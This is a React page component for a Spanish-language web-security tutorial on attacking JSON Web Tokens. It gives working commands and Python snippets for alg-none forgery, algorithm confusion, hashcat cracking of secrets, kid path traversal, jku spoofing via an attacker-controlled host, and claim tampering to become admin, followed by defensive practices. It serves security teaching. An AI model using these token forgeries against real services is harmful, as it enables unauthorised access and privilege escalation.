import React, { useState } from 'react';
import './pages.css';

const JWTAttacks = () => {
  const [copied, setCopied] = useState('');

  const handleCopy = (text, id) => {
    navigator.clipboard.writeText(text);
    setCopied(id);
    setTimeout(() => setCopied(''), 2000);
  };

  return (
    <div className="tutorial-page">
      {/* Header */}
      <header className="tutorial-header">
        <div className="breadcrumb">
          <a href="/hackademy">Hackademy</a> &gt; Web &gt; JWT Attacks
        </div>
        <h1 className="tutorial-title">JWT Attacks & Token Manipulation</h1>
        <p className="tutorial-subtitle">
          Manipulación de tokens JWT, algorithm confusion, cracking de secretos y escalada de privilegios
        </p>
        <div className="tutorial-meta">
          <span>🕒 25 min lectura</span>
          <span>👤 @y3rm4n</span>
          <span>🏷️ JWT, Tokens, Autenticación, Web Security</span>
        </div>
      </header>

      {/* Contenido principal */}
      <main className="tutorial-content">
        
        <div className="warning-box">
          <strong>⚠️ ADVERTENCIA LEGAL:</strong> Solo realiza ataques a JWT en sistemas 
          que sean tuyos o tengas permiso explícito para testear.
        </div>

        {/* METÁFORA INICIAL - PARA FACILITAR LA COMPRENSIÓN */}
        <h2>🧠 Entendiendo JWT con una metáfora</h2>
        <p>
          Imagina que vas a un concierto y te dan una <strong>pulsera de papel</strong> en la entrada. 
          Esa pulsera tiene escrito: <strong>"VIP - Acceso a zona exclusiva"</strong> y está sellada con un 
          <strong>sticker holográfico</strong> que garantiza que es auténtica.
        </p>
        <p>
          Esa pulsera es tu <strong>JWT</strong>. Tiene tres partes:
        </p>
        <ul>
          <li>El <strong>tipo de pulsera y el método de sellado</strong> (header) - Por ejemplo, "VIP" y "holograma dorado"</li>
          <li>La <strong>información sobre ti</strong> (payload) - "Acceso a backstage, entrada 45, nombre: Juan"</li>
          <li>El <strong>sticker holográfico</strong> (firma) - Garantiza que nadie ha modificado la pulsera</li>
        </ul>
        <p>
          Ahora, un atacante puede intentar varias cosas:
        </p>
        <ul>
          <li><strong>Arrancar el sticker</strong> y volver a ponerlo mal (algorithm none attack)</li>
          <li><strong>Confundir al personal</strong> para que acepten un sticker falso (algorithm confusion)</li>
          <li><strong>Adivinar cómo se hace el sticker</strong> si el método es débil (cracking de secretos)</li>
          <li><strong>Modificar lo que pone en la pulsera</strong> (escalada de privilegios)</li>
        </ul>

        <div className="note-box">
          <strong>📌 Relación metáfora - realidad:</strong>
          <ul style={{ marginTop: '0.5rem' }}>
            <li><strong>Pulsera de papel</strong> → Token JWT completo</li>
            <li><strong>Tipo de pulsera y método de sellado</strong> → Header (algoritmo, tipo)</li>
            <li><strong>Información escrita</strong> → Payload (datos del usuario, roles, etc.)</li>
            <li><strong>Sticker holográfico</strong> → Firma digital que valida la autenticidad</li>
            <li><strong>Arrancar el sticker</strong> → Eliminar la firma (algorithm none)</li>
            <li><strong>Sticker falso</strong> → Firma generada con método incorrecto</li>
            <li><strong>Adivinar el método del sticker</strong> → Crackear el secreto</li>
            <li><strong>Modificar lo escrito</strong> → Cambiar "user" por "admin" en el payload</li>
          </ul>
        </div>

        {/* CONTENIDO TÉCNICO ORIGINAL - SIN MODIFICACIONES */}
        <h2>¿Qué son los JSON Web Tokens (JWT)?</h2>
        <p>
          Los JWT son un estándar abierto (RFC 7519) para transmitir información entre partes 
          como un objeto JSON firmado digitalmente. Se utilizan ampliamente en autenticación 
          de APIs y aplicaciones modernas.
        </p>

        <div className="note-box">
          <strong>🔑 Estructura de un JWT:</strong>
          <p>Un JWT consta de tres partes separadas por puntos: Header.Payload.Signature</p>
        </div>

        <div className="code-block">
          <div className="code-header">
            <span>Ejemplo de JWT</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c', 'code0')}
            >
              {copied === 'code0' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c
          </code></pre>
        </div>

        <div className="code-block">
          <div className="code-header">
            <span>Header decodificado</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('{"alg":"HS256","typ":"JWT"}', 'code1')}
            >
              {copied === 'code1' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`{
  "alg": "HS256",
  "typ": "JWT"
}`}
          </code></pre>
        </div>

        <div className="code-block">
          <div className="code-header">
            <span>Payload decodificado</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('{"sub":"1234567890","name":"John Doe","iat":1516239022}', 'code2')}
            >
              {copied === 'code2' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`{
  "sub": "1234567890",
  "name": "John Doe",
  "iat": 1516239022
}`}
          </code></pre>
        </div>

        <h2>Instalación de Herramientas JWT</h2>
        
        <div className="code-block">
          <div className="code-header">
            <span>Instalar jwt-tool</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('npm install -g jwt-tool', 'code3')}
            >
              {copied === 'code3' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
npm install -g jwt-tool
          </code></pre>
        </div>

        <div className="code-block">
          <div className="code-header">
            <span>Instalar librerías Python</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('pip3 install pyjwt jwt-cracker', 'code4')}
            >
              {copied === 'code4' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
pip3 install pyjwt jwt-cracker
          </code></pre>
        </div>

        <h2>Ataques Comunes a JWT</h2>

        <h3>1. Ataque Algorithm None</h3>
        <p>Si el servidor acepta tokens sin firma (alg: none), podemos modificar el payload y eliminar la firma.</p>
        
        <div className="code-block">
          <div className="code-header">
            <span>Algorithm None Attack</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('jwt-tool <JWT> -X a', 'code5')}
            >
              {copied === 'code5' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# Con jwt-tool
jwt-tool eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiZ3Vlc3QifQ.signature -X a

# Manualmente (Python)
import jwt
token = jwt.encode({"user": "admin"}, "", algorithm="none")
print(token)`}
          </code></pre>
        </div>

        <h3>2. Algorithm Confusion (RS256 → HS256)</h3>
        <p>Cuando el servidor espera RS256 pero acepta HS256, podemos usar la clave pública como secreto.</p>
        
        <div className="code-block">
          <div className="code-header">
            <span>Algorithm Confusion</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('jwt-tool <JWT> -X k -pk public-key.pem', 'code6')}
            >
              {copied === 'code6' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# Obtener clave pública (normalmente en /jwks.json)
curl https://target.com/.well-known/jwks.json

# Atacar con jwt-tool
jwt-tool <JWT> -X k -pk public-key.pem

# Con Python
import jwt
with open('public-key.pem', 'rb') as f:
    public_key = f.read()
token = jwt.encode({"user": "admin"}, public_key, algorithm="HS256")
print(token)`}
          </code></pre>
        </div>

        <h3>3. Cracking de Secretos Débiles</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Fuerza bruta con hashcat</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt', 'code7')}
            >
              {copied === 'code7' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# Guardar JWT en archivo
echo "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiZ3Vlc3QifQ.signature" > jwt.txt

# Crackear con hashcat
hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt

# Con jwt-cracker
jwt-cracker <JWT> /usr/share/wordlists/rockyou.txt`}
          </code></pre>
        </div>

        <h3>4. KID Injection / Path Traversal</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Explotar campo KID</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('{"kid": "../../../../dev/null", "alg": "HS256"}', 'code8')}
            >
              {copied === 'code8' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# Modificar header con path traversal
header = {
    "alg": "HS256",
    "typ": "JWT",
    "kid": "../../../../dev/null"  # Usa archivo vacío como clave
}

# Firmar con clave vacía
import jwt
token = jwt.encode({"user": "admin"}, "", algorithm="HS256", headers=header)
print(token)`}
          </code></pre>
        </div>

        <h3>5. JWKS Spoofing</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Inyección JKU</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('{"jku": "https://attacker.com/jwks.json", "alg": "RS256"}', 'code9')}
            >
              {copied === 'code9' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# Crear JWKS malicioso en tu servidor
# jwks.json debe contener tu clave pública

# Modificar header
header = {
    "alg": "RS256",
    "typ": "JWT",
    "jku": "http://tu-servidor.com/jwks.json"
}

# Firmar con tu clave privada
with open('private.pem', 'rb') as f:
    private_key = f.read()
    
token = jwt.encode({"user": "admin"}, private_key, algorithm="RS256", headers=header)`}
          </code></pre>
        </div>

        <h2>Escalada de Privilegios</h2>
        
        <div className="code-block">
          <div className="code-header">
            <span>Manipular claims</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('{"role": "admin", "is_admin": true}', 'code10')}
            >
              {copied === 'code10' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# Claims comunes a modificar
- role, roles, group, groups
- is_admin, admin, administrator
- user_id, uid, sub
- permissions, scope

# Ejemplo
payload_original = {"user": "john", "role": "user"}
payload_modificado = {"user": "john", "role": "admin", "is_admin": true}`}
          </code></pre>
        </div>

        <h2>Cheat Sheet de Comandos</h2>
        
        <div className="code-block">
          <div className="code-header">
            <span>Referencia rápida</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('jwt-tool <JWT> -T # Decodificar\njwt-tool <JWT> -X a # Algorithm None\nhashcat -m 16500 jwt.txt rockyou.txt # Crackear\npython3 -c "import jwt; print(jwt.encode({\\"user\\":\\"admin\\"},\\"\\",algorithm=\\"none\\"))"', 'code11')}
            >
              {copied === 'code11' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# Decodificar JWT
jwt-tool <JWT> -T
echo "<JWT>" | jwt - 

# Algorithm None
jwt-tool <JWT> -X a
python3 -c "import jwt; print(jwt.encode({'user':'admin'}, '', algorithm='none'))"

# Crackear secreto
hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt
jwt-cracker <JWT> /usr/share/wordlists/rockyou.txt

# Algorithm Confusion
jwt-tool <JWT> -X k -pk public-key.pem

# Verificar JWT online
# https://jwt.io`}
          </code></pre>
        </div>

        <h2>Recursos y Herramientas</h2>
        <ul>
          <li>
            <a href="https://jwt.io" target="_blank" rel="noopener noreferrer">
              jwt.io - Debugger online
            </a>
          </li>
          <li>
            <a href="https://github.com/ticarpi/jwt_tool" target="_blank" rel="noopener noreferrer">
              JWT Tool - GitHub
            </a>
          </li>
          <li>
            <a href="https://portswigger.net/web-security/jwt" target="_blank" rel="noopener noreferrer">
              PortSwigger - JWT Attacks
            </a>
          </li>
          <li>
            <a href="https://github.com/danielmiessler/SecLists" target="_blank" rel="noopener noreferrer">
              SecLists - Diccionarios
            </a>
          </li>
        </ul>

        <div className="warning-box">
          <strong>⚠️ CHECKLIST DE SEGURIDAD:</strong>
          <ul>
            <li>☐ Probar algoritmo none</li>
            <li>☐ Probar algorithm confusion</li>
            <li>☐ Crackear secretos débiles</li>
            <li>☐ Probar KID injection</li>
            <li>☐ Probar JWKS spoofing</li>
            <li>☐ Manipular claims para escalar privilegios</li>
          </ul>
        </div>

        <div className="tip-box">
          <strong>✅ MEJORES PRÁCTICAS DEFENSIVAS:</strong>
          <ul>
            <li>Usar siempre algoritmos asimétricos (RS256, ES256)</li>
            <li>Validar algoritmo esperado, no confiar en el header</li>
            <li>Usar secretos fuertes (&gt;32 caracteres)</li>
            <li>Implementar expiración corta (15-60 minutos)</li>
            <li>Validar y sanitizar campo "kid"</li>
          </ul>
        </div>

      </main>

      {/* Navegación */}
      <footer className="tutorial-navigation">
        <a href="/hackademy/active-directory" className="nav-button prev">
          ← Active Directory Attacks
        </a>
        <a href="/hackademy/ssrf" className="nav-button next">
          SSRF - Server Side Request Forgery →
        </a>
      </footer>
    </div>
  );
};

export default JWTAttacks;